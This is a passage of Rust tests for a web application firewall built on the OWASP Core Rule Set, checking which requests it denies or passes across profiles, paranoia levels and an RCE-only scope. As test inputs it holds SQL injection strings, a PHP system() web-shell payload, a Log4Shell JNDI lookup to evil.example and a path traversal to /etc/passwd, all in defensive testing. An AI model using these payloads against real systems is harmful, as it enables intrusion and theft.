        for t in [json, "text/xml", form, "application/x-www-form-urlencoded", "image/png"] {
            assert_eq!(post(t, ""), "pass", "{t}");
        }
    }

    fn table(names: &[&str]) -> HttpRouteTable {
        HttpRouteTable {
            rules: names
                .iter()
                .map(|n| gw_model::v1alpha1::HttpRule {
                    waf: (!n.is_empty()).then(|| WafProfile { name: n.to_string(), ..Default::default() }),
                    ..Default::default()
                })
                .collect(),
            ..Default::default()
        }
    }

    #[test]
    fn profiles_are_compiled_once_and_kept_while_named() {
        use std::cell::RefCell;
        let compiled = RefCell::new(Vec::new());
        let compile = |p: &WafProfile| {
            compiled.borrow_mut().push(p.name.clone());
            match p.name.as_str() {
                "broken" => Err("does not compile".to_string()),
                "panics" => panic!("a bug in the engine"),
                _ => Ok(Arc::new(Waf::from_rules(RULES))),
            }
        };
        let tables = [table(&["a", "b", ""]), table(&["a", "broken", "panics"])];
        let first = Profiles::build_with(&tables, &Profiles::default(), compile);
        assert_eq!(*compiled.borrow(), ["a", "b", "broken", "panics"]);
        assert!(first.get("a").is_some() && first.get("b").is_some());
        // Left out: their rules answer 503. The panic stays here, rather
        // than stopping the xDS thread.
        assert!(first.get("broken").is_none() && first.get("panics").is_none());

        compiled.borrow_mut().clear();
        let second = Profiles::build_with(&[table(&["a", "c"])], &first, compile);
        assert_eq!(*compiled.borrow(), ["c"]);
        assert!(Arc::ptr_eq(first.get("a").unwrap(), second.get("a").unwrap()));
        // No longer named: dropped.
        assert!(second.get("b").is_none());
    }

    #[test]
    fn guarded_catches_a_panic() {
        assert_eq!(guarded(|| 1), Some(1));
        assert_eq!(guarded(|| -> u32 { panic!("a bug in the engine") }), None);
    }

    /// The real Core Rule Set, when GW_WAF_CRS_DIR names one.
    #[test]
    fn compiles_the_core_rule_set() {
        let Ok(crs) = crs() else { return };
        assert!(crs.technologies.len() > 100, "{} rules for some technology", crs.technologies.len());
        let sql_only = Waf::compile(&profile(&[WafTechnology::Php, WafTechnology::Java], vec![]), crs).unwrap();
        let attack = request("GET", "/?id=1%27%20OR%201=1--", &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")]);
        assert!(matches!(run(&sql_only, &attack, b""), Verdict::Deny { .. }));
        let clean = request("GET", "/?q=books", &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")]);
        assert_eq!(run(&sql_only, &clean, b""), Verdict::Pass);
        let no_sql = Waf::compile(&profile(&[WafTechnology::Sql], vec![]), crs).unwrap();
        assert!(no_sql.engine.rule_count() < sql_only.engine.rule_count());
    }

    /// A profile at paranoia level 1, the default.
    fn level1(without: &[WafTechnology], crs: &Crs) -> Arc<Waf> {
        let mut p = profile(without, vec![]);
        p.paranoia_level = 1;
        Waf::compile(&p, crs).unwrap()
    }

    fn crs_request(target: &str) -> RequestHeader {
        request("GET", target, &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*")])
    }

    /// The rules a denied request matched: those that scored it and 949110,
    /// which compared the score with the threshold. Each once.
    #[test]
    fn crs_matched_rules() {
        let Ok(crs) = crs() else { return };
        let waf = level1(&[], crs);
        let mut tx = waf.head(&crs_request("/?id=1%20UNION%20SELECT%20password%20FROM%20users--"), None, None, 80);
        assert!(matches!(body(&mut tx), Verdict::Deny { .. }));
        let ids = matched(&tx);
        assert!(ids.iter().any(|id| id.starts_with("942")), "{ids:?}");
        assert!(ids.contains(&"949110".to_string()), "{ids:?}");
        let mut unique = ids.clone();
        unique.sort();
        unique.dedup();
        assert_eq!(unique.len(), ids.len(), "{ids:?}");
        let mut tx = waf.head(&crs_request("/?q=books"), None, None, 80);
        assert_eq!(body(&mut tx), Verdict::Pass);
        assert_eq!(matched(&tx), Vec::<String>::new());
    }

    /// The six rules for both Unix and Windows run while either is listed.
    #[test]
    fn crs_rules_for_two_technologies() {
        let Ok(crs) = crs() else { return };
        use WafTechnology::*;
        for id in [932120, 932125, 932140, 932370, 932371, 932380] {
            let mut techs = crs.technologies.get(&id).cloned().unwrap_or_default();
            techs.sort_by_key(|t| *t as i32);
            assert_eq!(techs, [Unix, Windows], "rule {id}");
        }
        let removed = |without: &[WafTechnology]| directives(&profile(without, vec![]), crs).unwrap();
        assert!(!removed(&[Unix]).contains("932120"));
        assert!(!removed(&[Windows]).contains("932120"));
        assert!(removed(&[Unix, Windows]).contains("932120"));
    }

    /// Leaving out a technology lets its attacks through, and only its.
    #[test]
    fn crs_technologies_apply() {
        let Ok(crs) = crs() else { return };
        use WafTechnology::*;
        let php = crs_request("/?q=%3C%3Fphp%20system(%24_GET%5Bc%5D)%3B%20%3F%3E");
        let sqli = crs_request("/?id=1%20UNION%20SELECT%20password%20FROM%20users--");
        let all = level1(&[], crs);
        assert!(matches!(run(&all, &php, b""), Verdict::Deny { .. }));
        let no_php = level1(&[Php], crs);
        assert_eq!(run(&no_php, &php, b""), Verdict::Pass);
        assert!(matches!(run(&no_php, &sqli, b""), Verdict::Deny { .. }));
        // In a JSON body too: the Core Rule Set parses JSON by its type.
        let json = request(
            "POST",
            "/api",
            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", "application/json")],
        );
        assert!(matches!(run(&no_php, &json, br#"{"id":"1 UNION SELECT password FROM users--"}"#), Verdict::Deny { .. }));
        let no_sql = level1(&[Sql], crs);
        assert_eq!(run(&no_sql, &json, br#"{"id":"1 UNION SELECT password FROM users--"}"#), Verdict::Pass);
    }

    /// A higher paranoia level runs more rules.
    #[test]
    fn crs_paranoia_level() {
        let Ok(crs) = crs() else { return };
        let at = |pl: u32| {
            let mut p = profile(&[], vec![]);
            p.paranoia_level = pl;
            Waf::compile(&p, crs).unwrap()
        };
        // Many SQL special characters: rule 942432 (paranoia level 4) and
        // its siblings at 2 and 3.
        let odd = crs_request("/?q=a%27b%27c%27d%27e%27f%27g%27h%27i%27j%27k%27l%27m%27n");
        assert_eq!(run(&at(1), &odd, b""), Verdict::Pass);
        assert!(matches!(run(&at(4), &odd, b""), Verdict::Deny { .. }));
    }

    /// Ordinary requests pass at the default level. At level 2 "red", a
    /// Unix command, is reason enough (rule 932236).
    #[test]
    fn crs_clean_requests() {
        let Ok(crs) = crs() else { return };
        let waf = level1(&[], crs);
        for target in ["/", "/search?q=red+shoes&page=2", "/api/v1/users/42?fields=name,email", "/static/app.3f9a.js"] {
            assert_eq!(run(&waf, &crs_request(target), b""), Verdict::Pass, "{target}");
        }
        let json = request(
            "POST",
            "/api/orders",
            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", "application/json")],
        );
        assert_eq!(run(&waf, &json, br#"{"item":"A-12","qty":2,"note":"leave at the door"}"#), Verdict::Pass);
        let shoes = crs_request("/search?q=red+shoes");
        let mut p = profile(&[], vec![]);
        p.paranoia_level = 2;
        assert!(matches!(run(&Waf::compile(&p, crs).unwrap(), &shoes, b""), Verdict::Deny { .. }));
    }

    #[test]
    fn rce_scope_directives() {
        let crs = crs_of(concat!(
            "SecRule ARGS \"@rx a\" \"id:920100,phase:2,block,tag:'attack-protocol'\"\n",
            "SecRule ARGS \"@rx a\" \"id:920420,phase:2,block,tag:'attack-protocol'\"\n",
            "SecRule ARGS \"@rx a\" \"id:930100,phase:2,block,tag:'attack-lfi'\"\n",
            "SecRule ARGS \"@rx a\" \"id:932100,phase:2,block,tag:'attack-rce'\"\n",
            "SecRule ARGS \"@rx a\" \"id:942100,phase:2,block,tag:'attack-sqli'\"\n",
        ));
        let mut p = profile(&[], vec![]);
        let all = directives(&p, &crs).unwrap();
        assert!(!all.contains("920100") && !all.contains("text/plain") && !all.contains("_abck"), "{all}");
        p.scope = WafScope::Rce as i32;
        let rce = directives(&p, &crs).unwrap();
        assert!(rce.contains("SecRuleRemoveById 920100 942100\n"), "{rce}");
        assert!(rce.contains("|text/plain|") && rce.contains("!REQUEST_COOKIES:_abck"), "{rce}");
    }

    /// Scope RCE: RCE payloads denied, a SQL injection and a beacon not.
    #[test]
    fn crs_rce_scope() {
        let Ok(crs) = crs() else { return };
        let mut p = profile(&[], vec![]);
        p.paranoia_level = 1;
        p.scope = WafScope::Rce as i32;
        let waf = Waf::compile(&p, crs).unwrap();
        let headers = |ct| [("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Content-Type", ct)];
        let form = request("POST", "/", &headers("application/x-www-form-urlencoded"));
        assert!(matches!(run(&waf, &form, b"x=<?php system('id'); ?>"), Verdict::Deny { .. }));
        let log4shell = crs_request("/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D");
        assert!(matches!(run(&waf, &log4shell, b""), Verdict::Deny { .. }));
        let java = request("POST", "/", &headers("application/x-java-serialized-object"));
        assert!(matches!(run(&waf, &java, b"\xac\xed\x00\x05sr"), Verdict::Deny { .. }));
        let traversal = crs_request("/static/..%2f..%2f..%2fetc/passwd");
        assert!(matches!(run(&waf, &traversal, b""), Verdict::Deny { .. }));
        let sqli = crs_request("/?q=1%20UNION%20SELECT%20password%20FROM%20users--");
        assert_eq!(run(&waf, &sqli, b""), Verdict::Pass);
        let beacon = request("POST", "/collect", &headers("text/plain;charset=UTF-8"));
        assert_eq!(run(&waf, &beacon, br#"{"e":"page_view","t":1765000000}"#), Verdict::Pass);
        let cookie = request(
            "GET",
            "/",
            &[("Host", "a.example"), ("User-Agent", "t"), ("Accept", "*/*"), ("Cookie", "_abck=0~-1~YAAQ; x=1")],
        );
        assert_eq!(run(&waf, &cookie, b""), Verdict::Pass);
    }
}
